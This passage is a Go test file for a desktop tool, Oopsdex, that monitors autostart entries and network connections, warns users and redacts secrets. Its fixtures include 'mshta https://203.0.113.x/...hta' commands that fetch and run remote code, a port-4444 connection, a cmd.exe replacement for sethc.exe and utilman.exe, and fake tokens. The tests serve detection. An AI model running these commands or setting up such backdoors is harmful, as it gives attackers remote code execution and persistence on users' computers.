	c.watch.Next()
	if v := c.wantTitle(t, "One program wants to stay on your computer"); len(v.Items) != 1 {
		t.Errorf("who knows one script knows the other: %+v", v.Items)
	}
}

// One wrong click must not be final.
func TestTakeBack(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad), start("Other", "mshta https://203.0.113.25/b.hta")}
	c.first()
	c.notices = nil
	before := c.watch.View()
	if err := c.watch.Know(before.Items[0].ID); err != nil {
		t.Fatal(err)
	}
	if v := c.watch.View(); v.Top != TopAnswer || len(v.Items) != 1 || len(v.Known) != 1 {
		t.Errorf("got %+v", v)
	}
	if err := c.watch.Undo(); err != nil {
		t.Fatal(err)
	}
	if v := c.watch.View(); v.Top != TopItem || len(v.Items) != 2 || v.Items[0].ID != before.Items[0].ID || len(v.Known) > 0 {
		t.Errorf("after undo: %+v", v)
	}
	if err := c.watch.Undo(); err == nil {
		t.Error("a second undo gives no error")
	}

	// Later, in the list of what somebody knows.
	c.watch.Know(before.Items[0].ID)
	c.watch.Next()
	known := c.watch.View().Known
	if err := c.watch.TakeBack(known[0].ID); err != nil {
		t.Fatal(err)
	}
	c.later()
	v := c.wantTitle(t, "Look at these 2 programs")
	if len(v.Known) > 0 || strings.Contains(v.Items[0].Says, "new") || v.Items[0].When != "" {
		t.Errorf("got %+v and %+v", v.Known, v.Items[0]) // it isn't new
	}
	c.wantNotices(t) // they are looking at it
	if err := c.watch.TakeBack(known[0].ID); err == nil && len(c.watch.View().Items) != 2 {
		t.Error("it takes something else back")
	}
	if err := c.watch.TakeBack(99); err == nil {
		t.Error("no error for something that isn't in the list")
	}

	// Something new is more important than the text about the last answer.
	c.watch.Know(v.Items[0].ID)
	c.starts = append(c.starts, start("Third", "mshta https://203.0.113.26/c.hta"))
	c.later()
	c.wantTitle(t, "Look at these 2 programs")
}

// If it can't save the answer, the item stays, with a sentence that everybody understands.
func TestCannotSave(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	if err := os.Mkdir(c.known+".part", 0o700); err != nil {
		t.Fatal(err)
	}
	err := c.watch.Know(c.watch.View().Items[0].ID)
	var problem *Problem
	if !errors.As(err, &problem) || problem.Says != notSaved || problem.Detail == "" {
		t.Errorf("got %+v", err)
	}
	c.wantTitle(t, "One program wants to stay on your computer")
}

func TestBrokenKnown(t *testing.T) {
	c := newComputer(t)
	if err := os.WriteFile(c.known, []byte("{"), 0o600); err != nil {
		t.Fatal(err)
	}
	c.watch = New(c.watch.o)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	if v := c.watch.View(); v.Problem == nil || v.Problem.Detail == "" || len(v.Items) != 1 {
		t.Errorf("got the problem %v and %d items", v.Problem, len(v.Items))
	}
}

func TestStop(t *testing.T) {
	c := newComputer(t)
	c.connections = []guard.Connection{talks("/opt/chat", "203.0.113.24:443")}
	c.first()
	c.watch.Stop(time.Hour)
	v := c.wantTitle(t, "Paused until 15:02")
	if !v.Stopped || len(v.Programs) > 0 {
		t.Errorf("got %+v", v)
	}
	c.starts = []guard.Start{start("Loader", bad)}
	c.later()
	c.wantNotices(t)
	c.now = c.now.Add(time.Hour)
	c.later() // the time is over
	select {
	case <-c.watch.again: // see Run
	default:
		t.Fatal("it doesn't look again")
	}
	c.later()
	c.wantNotices(t, "Look at Loader")
	if c.watch.Stopped() {
		t.Error("still stopped")
	}

	c.watch.Stop(24 * time.Hour)
	c.watch.Know(1)
	c.watch.Next()
	c.wantTitle(t, "Paused until 10 March, 15:03")
	c.watch.Start()
	c.wantTitle(t, "Oopsdex is watching")
}

// A pause must not get longer when somebody sets the clock back.
func TestStopAndClock(t *testing.T) {
	c := newComputer(t)
	c.first()
	c.watch.Stop(time.Hour)
	c.now = c.now.Add(10 * time.Minute)
	if c.watch.watching() || !c.watch.Stopped() {
		t.Error("the pause is over after 10 minutes")
	}
	c.now = c.now.Add(-7 * 24 * time.Hour)
	c.watch.watching()
	if c.watch.Stopped() {
		t.Error("the pause lasts a week longer")
	}

	// Only 30 minutes back: the clock that nobody can change says when it is over.
	now := time.Now()
	c.watch.now = func() time.Time { return now }
	c.watch.Stop(time.Hour)
	c.watch.pausedAt = now.Add(-time.Hour)
	c.watch.until = now.Round(0).Add(30 * time.Minute)
	c.watch.watching()
	if c.watch.Stopped() {
		t.Error("the pause lasts more than an hour")
	}
}

func TestStartWithComputer(t *testing.T) {
	c := newComputer(t)
	c.first()
	if v := c.watch.View(); v.Startup {
		t.Errorf("it is on already: %+v", v)
	}
	c.broken = errors.New("the folder is read only")
	if err := c.watch.SetStartup(true); err == nil {
		t.Error("no error")
	}
	c.broken = nil
	for _, on := range []bool{true, false} {
		if err := c.watch.SetStartup(on); err != nil {
			t.Fatal(err)
		}
		if v := c.watch.View(); v.Startup != on || c.watch.StartsWithComputer() != on {
			t.Errorf("%v: got %+v", on, v)
		}
		if saved := c.watch.o.Settings; (saved.Startup == "/opt/oopsdex") != on {
			t.Errorf("%v: saved %+v", on, saved)
		}
	}
}

// Without this, "oopsdex guard" would show the app: on Windows, it is in a folder of the user.
func TestTrustMyself(t *testing.T) {
	c := newComputer(t)
	me := start("Oopsdex", "/tmp/oopsdex --hidden")
	c.starts = []guard.Start{me}
	c.first()
	c.wantNotices(t)
	known, err := guard.OpenKnown(c.known)
	if err != nil {
		t.Fatal(err)
	}
	findings := me.Judge(c.watch.o.Signs)
	if len(findings) == 0 {
		t.Fatal("the test needs a finding")
	}
	for _, f := range findings {
		if !known.Has(f) {
			t.Errorf("%q isn't known", f.Why)
		}
	}
}

func TestClose(t *testing.T) {
	c := newComputer(t)
	if c.watch.MayClose() || !c.watch.View().Closing {
		t.Error("the first time, it doesn't say that Oopsdex stays")
	}
	c.watch.Stay()
	if c.watch.View().Closing || c.watch.MayClose() {
		t.Error("nobody read it, but it closes")
	}
	if !c.watch.MayClose() {
		t.Error("the second click on the cross doesn't close the window")
	}
	if !c.watch.MayClose() || !c.watch.o.Settings.Told {
		t.Error("it says it again")
	}
}

// Everything from outside is made ready before it goes to the page.
func TestTextFromOutside(t *testing.T) {
	c := newComputer(t)
	c.first()
	secret := "ghp_" + strings.Repeat("a1B2", 9)
	c.starts = []guard.Start{
		start("<img src=x>\u202etxt."+strings.Repeat("long", 50)+".pdf.exe", "/tmp/x --token "+secret),
		start("Chat", "/opt/chat --token "+secret),
	}
	c.later()
	data, err := json.Marshal(c.watch.View())
	if err != nil {
		t.Fatal(err)
	}
	for _, never := range []string{secret, "\u202e", `\u202e`} {
		if strings.Contains(string(data), never) {
			t.Errorf("the page gets %q", never)
		}
	}
	name := []rune(c.watch.View().Items[0].Name)
	if len(name) != maxName || !strings.HasPrefix(string(name), "<img src=x>?txt.") || !strings.HasSuffix(string(name), "long.pdf.exe") {
		t.Errorf("got the name %q", string(name)) // the page shows HTML as text
	}
	if strings.Contains(strings.Join(c.notices, " "), "/tmp/x") {
		t.Errorf("a notification has a command: %q", c.notices)
	}
}

// A button Copy copies exactly what the page shows, so a password that the page hides stays hidden. Other numbers copy
// nothing, also after the list of texts began again.
func TestCopy(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Sync", "/opt/sync --to db password=Winter2024"), start("Loader", bad)}
	c.first()
	c.connections = []guard.Connection{talks("/opt/chat", "[2606:4700::1]:443"), talks("/opt/chat", "203.0.113.5:443"), talks("/opt/chat", "203.0.113.5:80")}
	c.watch.tick(1)
	v := c.watch.View()
	text := func(n int) string {
		t.Helper()
		got, err := c.watch.CopyText(n)
		if err != nil {
			t.Errorf("the number %d: %v", n, err)
		}
		return got
	}
	sync := slices.IndexFunc(v.Starts, func(s Start) bool { return s.Name == "Sync" })
	loader := slices.IndexFunc(v.Items, func(i Item) bool { return i.Name == "Loader" })
	chat := slices.IndexFunc(v.Programs, func(p Program) bool { return p.Name == "chat" })
	if sync < 0 || loader < 0 || chat < 0 || len(v.Programs[chat].Addresses) != 3 {
		t.Fatalf("got %+v, %+v and %+v", v.Starts, v.Items, v.Programs)
	}
	if s := v.Starts[sync]; s.Command != "/opt/sync --to db password=[hidden]" || text(s.Copy) != s.Command {
		t.Errorf("the page shows %q, and it copies %q", s.Command, text(s.Copy))
	}
	if i := v.Items[loader]; text(i.Copy) != bad {
		t.Errorf("got %+v, and it copies %q", i, text(i.Copy))
	}
	for _, a := range v.Programs[chat].Addresses {
		if text(a.Copy) != a.Address {
			t.Errorf("%s copies %q", a.Address, text(a.Copy))
		}
		for _, b := range v.Programs[chat].Addresses {
			if (a.Address == b.Address) != (a.Copy == b.Copy) {
				t.Errorf("%+v and %+v", a, b) // the same address at two ports is the same text
			}
		}
	}
	for _, wrong := range []int{0, -1, c.watch.copied + 1} {
		if got, err := c.watch.CopyText(wrong); err == nil {
			t.Errorf("the number %d copies %q", wrong, got)
		}
	}

	old := v.Starts[sync].Copy
	c.watch.mu.Lock()
	for i := range maxCopies {
		c.watch.copyOf(fmt.Sprint("text ", i))
	}
	c.watch.mu.Unlock()
	if got, err := c.watch.CopyText(old); err == nil {
		t.Errorf("an old number copies %q", got)
	}
	if s := c.watch.View().Starts[sync]; s.Copy == old || s.Copy <= maxCopies || text(s.Copy) != s.Command {
		t.Errorf("again: %+v copies %q", s, text(s.Copy))
	}
}

// Empty lists are [] and never null, because the page goes through them.
func TestNoNull(t *testing.T) {
	c := newComputer(t)
	for _, when := range []string{"before", "after"} {
		data, _ := json.Marshal(c.watch.View())
		if strings.Contains(string(data), "null") {
			t.Errorf("%s the first look: %s", when, data)
		}
		c.starts, c.connections = []guard.Start{start("Loader", bad)}, []guard.Connection{talks("/tmp/x", "203.0.113.24:443")}
		c.first()
	}
}

// A name can have signs that nobody sees, so that it looks like another one.
func TestInvisibleSigns(t *testing.T) {
	w := newComputer(t).watch
	for text, want := range map[string]string{
		"Micro\u200bsoft": "Micro?soft", "a\u200db": "a?b", "\ufeffa": "?a", "a\u2028b": "a?b", "a\u2029b": "a?b", "a\u00adb": "a?b", "a\u3164b": "a?b",
		"Zażółć 微信 ❤️": "Zażółć 微信 ❤️",
	} {
		if got := w.clean(text, maxName); got != want {
			t.Errorf("%q: got %q", text, got)
		}
	}
}

// A command can have a MB. The page must not wait for it.
func TestLongText(t *testing.T) {
	c := newComputer(t)
	secret := "ghp_" + strings.Repeat("a1B2", 9)
	command := "mshta https://203.0.113.24/a.hta --token " + secret + strings.Repeat(" some more", 1e5) + " --token " + secret + " last"
	c.starts = []guard.Start{start("Loader", command)}
	c.first()
	began := time.Now()
	for range 10 {
		c.watch.View()
	}
	if took := time.Since(began); took > 5*time.Second {
		t.Errorf("10 views take %v", took)
	}
	got := c.watch.View().Items[0].Command
	if n := len([]rune(got)); n != maxText || !strings.HasPrefix(got, "mshta https://203.0.113.24/a.hta --token") || !strings.HasSuffix(got, "last") || strings.Contains(got, "a1B2") {
		t.Errorf("got %d letters: %.200s", n, got)
	}

	// A name that begins a private key hides only itself.
	c.watch.clean("-----BEGIN PRIVATE KEY-----", maxName)
	if got := c.watch.clean("Editor", maxName); got != "Editor" {
		t.Errorf("got %q", got)
	}
}

func TestZoom(t *testing.T) {
	w := newComputer(t).watch
	if got := w.Zoom(); got != 1 {
		t.Errorf("got %v", got)
	}
	w.SetZoom(1.5)
	if got := w.Zoom(); got != 1.5 {
		t.Errorf("got %v", got)
	}
}

func TestOnlyWarnings(t *testing.T) {
	c := newComputer(t)
	c.first()
	if err := c.watch.SetOnlyWarnings(true); err != nil || !c.watch.View().OnlyWarnings {
		t.Fatalf("got %v", err)
	}
	c.starts = []guard.Start{start("Chat", "/opt/chat"), start("Loader", bad)}
	c.extensions = append(c.extensions, guard.Extension{ID: "maker.new", Version: "1", Editor: "Cursor", FromFile: true})
	c.later()
	c.connections = []guard.Connection{talks("/home/ada/Downloads/updater", "203.0.113.24:4444")}
	c.later()
	c.wantNotices(t, "Look at Loader", "updater is online")
	if v := c.watch.View(); len(v.News) != 2 {
		t.Errorf("the page has %d news, want also the ones without a notice", len(v.News))
	}
	for range maxBeats { // nobody warns about anything while it can't look, so this isn't left out
		c.watch.beat()
	}
	c.wantNotices(t, "Oopsdex can't look at your computer")

	c.watch.SetOnlyWarnings(false)
	c.starts = append(c.starts, start("Music", "/opt/music"))
	c.later()
	c.wantNotices(t, "Music starts by itself now")
}

func TestWeekly(t *testing.T) {
	c := newComputer(t)
	var texts []string
	c.watch.o.Notify = func(list ...notice.Notice) {
		for _, n := range list {
			texts = append(texts, fmt.Sprint(n.Title, ": ", n.Text, " ", n.Alone))
		}
	}
	if c.now = c.now.Add(30 * 24 * time.Hour); c.watch.View().Weekly || c.watch.WeekIsOver() {
		t.Error("it is on, and nobody wanted it")
	}
	if err := c.watch.SetWeekly(true); err != nil || !c.watch.View().Weekly || c.watch.WeekIsOver() {
		t.Errorf("right after somebody turned it on: %v", err)
	}
	c.now = c.now.Add(week - time.Minute)
	c.watch.SetWeekly(true) // nothing new
	if c.watch.WeekIsOver() {
		t.Error("it comes too early")
	}
	if c.now = c.now.Add(time.Minute); !c.watch.WeekIsOver() {
		t.Error("it doesn't come after a week")
	}
	c.watch.Stop(time.Hour)
	if c.watch.WeekIsOver() {
		t.Error("it comes while somebody stopped the looks")
	}
	c.watch.Start()
	c.watch.o.Settings.Asked = false
	if c.watch.WeekIsOver() {
		t.Error("it comes in the first start")
	}
	c.watch.o.Settings.Asked = true

	c.watch.SetOnlyWarnings(true)
	c.watch.SayWeek("In the last seven days.")
	if want := []string{"Weekly summary: In the last seven days. true"}; !slices.Equal(texts, want) || c.watch.WeekIsOver() {
		t.Errorf("got %q", texts)
	}
	c.now = c.now.Add(week)
	if c.watch.SayWeek(""); len(texts) != 1 || c.watch.WeekIsOver() {
		t.Errorf("a week without a scan: %q", texts)
	}
	// It remembers the time after a restart, and somebody can set the clock back.
	file := filepath.Join(filepath.Dir(c.known), "app.json")
	c.watch.o.Settings = settings.Open(file)
	if c.now = c.now.Add(week - time.Second); c.watch.WeekIsOver() {
		t.Error("after a restart, it comes too early")
	}
	c.now = c.now.Add(-365 * 24 * time.Hour)
	if c.watch.WeekIsOver() {
		t.Error("it comes with the old clock")
	}
	if c.now = c.now.Add(week); !c.watch.WeekIsOver() {
		t.Error("with the old clock, it never comes again")
	}
	// If it can't remember the time, it says nothing: otherwise, it would say it every few minutes.
	if err := os.Mkdir(filepath.Join(filepath.Dir(c.known), "taken.json"), 0o700); err != nil {
		t.Fatal(err)
	}
	c.watch.o.Settings = settings.Open(filepath.Join(filepath.Dir(c.known), "taken.json"))
	if c.watch.SayWeek("Again."); len(texts) != 1 {
		t.Errorf("got %q", texts)
	}
}

func TestLook(t *testing.T) {
	c := newComputer(t)
	for _, look := range []string{settings.Dark, settings.Light, ""} {
		if err := c.watch.SetLook(look); err != nil || c.watch.Look() != look || c.watch.View().Look != look {
			t.Errorf("%q: got %q, %v", look, c.watch.Look(), err)
		}
	}
	if err := c.watch.SetLook("green"); err == nil || c.watch.Look() != "" {
		t.Errorf("got %q, %v", c.watch.Look(), err)
	}
	// What it can't save, it doesn't show either. Otherwise, it would be another one after a restart.
	folder := filepath.Dir(c.known)
	if err := os.Mkdir(filepath.Join(folder, "taken.json"), 0o700); err != nil {
		t.Fatal(err)
	}
	c.watch.o.Settings = settings.Open(filepath.Join(folder, "taken.json"))
	var problem *Problem
	if err := c.watch.SetLook(settings.Dark); !errors.As(err, &problem) || problem.Detail == "" || c.watch.Look() != "" {
		t.Errorf("got %q, %v", c.watch.Look(), err)
	}
}

// A scan has its own list of what somebody knows: files by their content.
func TestLearn(t *testing.T) {
	c := newComputer(t)
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	if err := c.watch.Learn("tool.exe", "ab12", nil); err != nil {
		t.Fatal(err)
	}
	c.watch.Learn("tool.exe", "ab12", nil) // not twice
	v := c.watch.View()
	if !c.watch.Knows("ab12") || c.watch.Knows("ab13") || c.watch.Knows("") || len(v.Known) != 1 || v.Known[0].Name != "tool.exe" || len(v.Items) != 1 {
		t.Errorf("got %+v", v.Known)
	}
	if err := c.watch.TakeBack(v.Known[0].ID); err != nil || c.watch.Knows("ab12") || len(c.watch.View().Known) != 0 {
		t.Errorf("it still knows it: %v", err)
	}
	// What starts by itself is in the list of "oopsdex guard", so the page Home doesn't show it any more either.
	i := c.watch.items[0]
	if err := c.watch.Learn("Loader", "", i.Findings); err != nil {
		t.Fatal(err)
	}
	if known, err := guard.OpenKnown(c.watch.o.Known); err != nil || !known.Has(i.Findings[0]) {
		t.Errorf("it isn't in the file: %v", err)
	}
	c.later()
	if v := c.watch.View(); len(v.Items) != 0 || len(v.Known) != 1 {
		t.Errorf("Home still shows it: %+v", v.Items)
	}
}

func TestStarting(t *testing.T) {
	c := newComputer(t)
	line := func(mark, text string) {
		t.Helper()
		if got := c.watch.View().Starting; got.Mark != mark || !strings.Contains(got.Text, text) {
			t.Errorf("got %+v, want %s %q", got, mark, text)
		}
	}
	line("now", "is looking")
	c.starts = []guard.Start{start("Chat", "/opt/chat")}
	c.first()
	line("ok", "1 program starts by itself, nothing new")
	c.starts = append(c.starts, start("Music", "/opt/music"))
	c.later()
	line("ok", "2 programs start by themselves, 1 new")
	c.watch.Stop(time.Hour)
	line("ask", "doesn't look for new ones") // so it doesn't say that there are none
	c.watch.Start()
	c.starts = append(c.starts, start("Loader", bad))
	c.later()
	line("bad", "1 to look at")
}

func TestKnowTellsTheHistory(t *testing.T) {
	c := newComputer(t)
	var names []string
	c.watch.o.Knows = func(name string) { names = append(names, name); c.watch.Say(nil) } // it can use the Watch
	c.starts = []guard.Start{start("Loader", bad)}
	c.first()
	id := c.watch.View().Items[0].ID
	if c.watch.Know(id) != nil || c.watch.Know(id) == nil || len(names) != 1 || names[0] != "Loader" {
		t.Errorf("got %q", names)
	}
}

// Who knows cmd.exe in place of one program doesn't know it in place of another one.
func TestInPlaceOf(t *testing.T) {
	instead := func(of string) guard.Start {
		return guard.Start{Name: "cmd.exe", Command: "cmd.exe", Program: `C:\Windows\System32\cmd.exe`, From: `HKLM\Options\` + of, Way: guard.WayInstead, Of: of}
	}
	c := newComputer(t)
	c.starts = []guard.Start{instead("sethc.exe")}
	c.first()
	c.wantNotices(t, "Look at cmd.exe")
	v := c.wantTitle(t, "One program wants to stay on your computer")
	if i := v.Items[0]; i.Says != "starts in place of sethc.exe" || i.Short != "it opens without a password" {
		t.Errorf("got %q and %q", i.Says, i.Short)
	}
	known := v.Items[0].ID

	c.starts = append(c.starts, instead("utilman.exe"), guard.Start{Name: "Tool", Command: `C:\Tool\tool.exe`, Program: `C:\Tool\tool.exe`, From: `HKLM\Services\Tool`, Way: guard.WayService})
	c.later()
	c.wantNotices(t, "Tool runs as a service now", "Look at cmd.exe")
	if v = c.wantTitle(t, "Look at these 2 programs"); v.News[0].Says != "runs as a service" {
		t.Errorf("got the news %+v", v.News)
	}
	if err := c.watch.Know(known); err != nil {
		t.Fatal(err)
	}
	c.watch.Next()
	if v = c.watch.View(); len(v.Items) != 1 || !strings.HasPrefix(v.Items[0].Says, "starts in place of utilman.exe") {
		t.Fatalf("got %+v", v.Items)
	}

	c.starts = c.starts[:1]
	c.later()
	if says := c.watch.View().Items[0].Says; says != "starts in place of utilman.exe. This entry was there from 14:02 to 14:03, and isn't there any more" {
		t.Errorf("got %q", says)
	}
}

// TestTurnedOff is for programs that somebody turned off in the Task Manager of Windows.
func TestTurnedOff(t *testing.T) {
	c := newComputer(t)
	chat, sync := start("Chat", "/opt/chat"), start("Sync", "/opt/sync")
	strange := start("Strange", bad)
	c.starts = []guard.Start{chat, sync, strange}
	c.watch.lookAtStarts()
	if v := c.watch.View(); v.Starts[1].Off || v.Items[0].Off || strings.Contains(v.Starting.Text, "turned off") {
		t.Errorf("nobody turned it off: %+v", v)
	}
	before := len(c.notices)
	sync.Off, strange.Off = true, true
	c.starts = []guard.Start{chat, sync, strange}
	c.watch.lookAtStarts()
	v := c.watch.View()
	if v.Starts[0].Off || !v.Starts[1].Off || !v.Starts[2].Off {
		t.Errorf("got %+v", v.Starts)
	}
	if len(v.Items) != 1 || !v.Items[0].Off || v.Items[0].Gone {
		t.Errorf("the warning must stay, because somebody can turn it on again: %+v", v.Items)
	}
	if want := "1 program starts by itself, 2 are turned off, 1 to look at"; v.Starting.Text != want {
		t.Errorf("got %q", v.Starting.Text)
	}
	if len(c.notices) != before {
		t.Errorf("this isn't news: %q", c.notices[before:])
	}
}

func TestFileChanged(t *testing.T) {
	c := newComputer(t)
	folder := t.TempDir()
	file := func(name string, at time.Time) string {
		file := filepath.Join(folder, name)
		if err := os.WriteFile(file, nil, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Chtimes(file, at, at); err != nil {
			t.Fatal(err)
		}
		return file
	}
	of := func(name, program, script string) guard.Start {
		return guard.Start{Name: name, Command: program + " " + script, Program: program, Script: script, From: "HKCU Run"}
	}
	node := file("node", time.Date(2020, 1, 2, 3, 4, 0, 0, time.Local))
	c.starts = []guard.Start{
		of("program", node, ""),
		of("script", node, file("agent.js", time.Date(2025, 12, 30, 21, 14, 0, 0, time.Local))),
		of("missing script", node, "agent.js"),
		of("missing", filepath.Join(folder, "gone"), ""),
		of("old", file("old", time.Date(1980, 1, 1, 0, 0, 0, 0, time.UTC)), ""),
		of("another computer", `\\server\share\tool.exe`, ""),
		of("folder", folder, ""),
	}
	c.watch.lookAtStarts()
	want := []string{"2 January 2020, 03:04", "30 December 2025, 21:14", "2 January 2020, 03:04", "", "", "", ""}
	for n, s := range c.watch.View().Starts {
		if s.Changed != want[n] {
			t.Errorf("%s: got %q, want %q", s.Name, s.Changed, want[n])
		}
	}
}

// The clock that Go uses for two times of the same run stands still while the computer sleeps. A week would take a month then.
func TestWeekOfTheWall(t *testing.T) {
	c := newComputer(t)
	c.watch.now = time.Now
	c.watch.SetScanWeekly(true)
	c.watch.SetWeekly(true)
	for range 2 {
		for what, at := range map[string]time.Time{"the scan": c.watch.o.Settings.ScanFrom, "the summary": c.watch.o.Settings.WeekFrom} {
			if strings.Contains(at.String(), " m=") {
				t.Errorf("%s: %s", what, at)
			}
		}
		c.watch.ScanBegins()
		c.watch.SayWeek("")
	}
}

func TestScanWeekly(t *testing.T) {
	c := newComputer(t)
	if c.now = c.now.Add(30 * 24 * time.Hour); c.watch.View().ScanWeekly || c.watch.ScanIsDue() {
		t.Error("it is on, and nobody wanted it")
	}
	if err := c.watch.SetScanWeekly(true); err != nil || !c.watch.View().ScanWeekly || c.watch.ScanIsDue() {
		t.Errorf("right after somebody turned it on: %v", err)
	}
	c.now = c.now.Add(week - time.Minute)
	c.watch.SetScanWeekly(true) // nothing new
	if c.watch.ScanIsDue() {
		t.Error("it comes too early")
	}
	if c.now = c.now.Add(3 * week); !c.watch.ScanIsDue() {
		t.Error("the computer was off, and the scan doesn't come later")
	}
	c.watch.Stop(time.Hour)
	if c.watch.ScanIsDue() {
		t.Error("it comes while somebody stopped the looks")
	}
	c.watch.Start()
	if err := c.watch.ScanBegins(); err != nil || c.watch.ScanIsDue() {
		t.Errorf("it comes twice: %v", err)
	}
	c.now = c.now.Add(-30 * 24 * time.Hour) // somebody sets the clock back
	if c.watch.ScanIsDue() {
		t.Error("it comes too early")
	}
	if c.now = c.now.Add(week); !c.watch.ScanIsDue() {
		t.Error("it waits until the clock is where it was")
	}
	if c.watch.SetScanWeekly(false); c.watch.ScanIsDue() || c.watch.View().ScanWeekly {
		t.Error("it is still on")
	}
}

func TestTurn(t *testing.T) {
	c := newComputer(t)
	mine, all := start("Chat", "/opt/chat"), start("Sync", "/opt/sync")
	all.From = "HKLM Run"
	strange := start("Strange", bad)
	c.starts = []guard.Start{mine, all, strange}
	var did []string
	var fails error
	c.watch.o.Computer.WhoTurnsOff = func(s guard.Start) guard.TurnsOff {
		if s.From == "HKLM Run" {
			return guard.Administrator
		}
		return guard.User
	}
	c.watch.o.Computer.TurnOff = func(s guard.Start, off bool) error {
		did = append(did, fmt.Sprint(s.Name, " ", off))
		return fails
	}
	c.first()
	v := c.watch.View()
	if v.Starts[0].Turn == 0 || v.Starts[0].Turns != "user" || v.Starts[1].Turn != 0 || v.Starts[1].Turns != "admin" || v.Items[0].Turn == 0 || v.Items[0].Turn != v.Starts[2].Turn || len(did) > 0 {
		t.Fatalf("got %+v, %+v and %q", v.Starts, v.Items, did)
	}
	id := v.Starts[0].Turn
	if err := c.watch.Turn(id, true); err != nil || !c.watch.View().Starts[0].Off {
		t.Errorf("it isn't off at once: %v", err)
	}
	if err := c.watch.Turn(id, false); err != nil || c.watch.View().Starts[0].Off {
		t.Errorf("it isn't on again: %v", err)
	}
	for _, other := range []int{0, 999} {
		if c.watch.Turn(other, true) == nil {
			t.Errorf("%d is no program", other)
		}
	}
	fails = guard.ErrStartChanged
	var problem *Problem
	if err := c.watch.Turn(id, true); !errors.As(err, &problem) || !strings.Contains(problem.Says, "changed in the meantime") || c.watch.View().Starts[0].Off {
		t.Errorf("got %v", err)
	}
	if want := []string{"Chat true", "Chat false", "Chat true"}; !slices.Equal(did, want) {
		t.Errorf("got %q", did)
	}
	c.starts = []guard.Start{all}
	c.later()
	if c.watch.Turn(id, true) == nil || len(did) != 3 {
		t.Errorf("it isn't there any more: %q", did)
	}
}
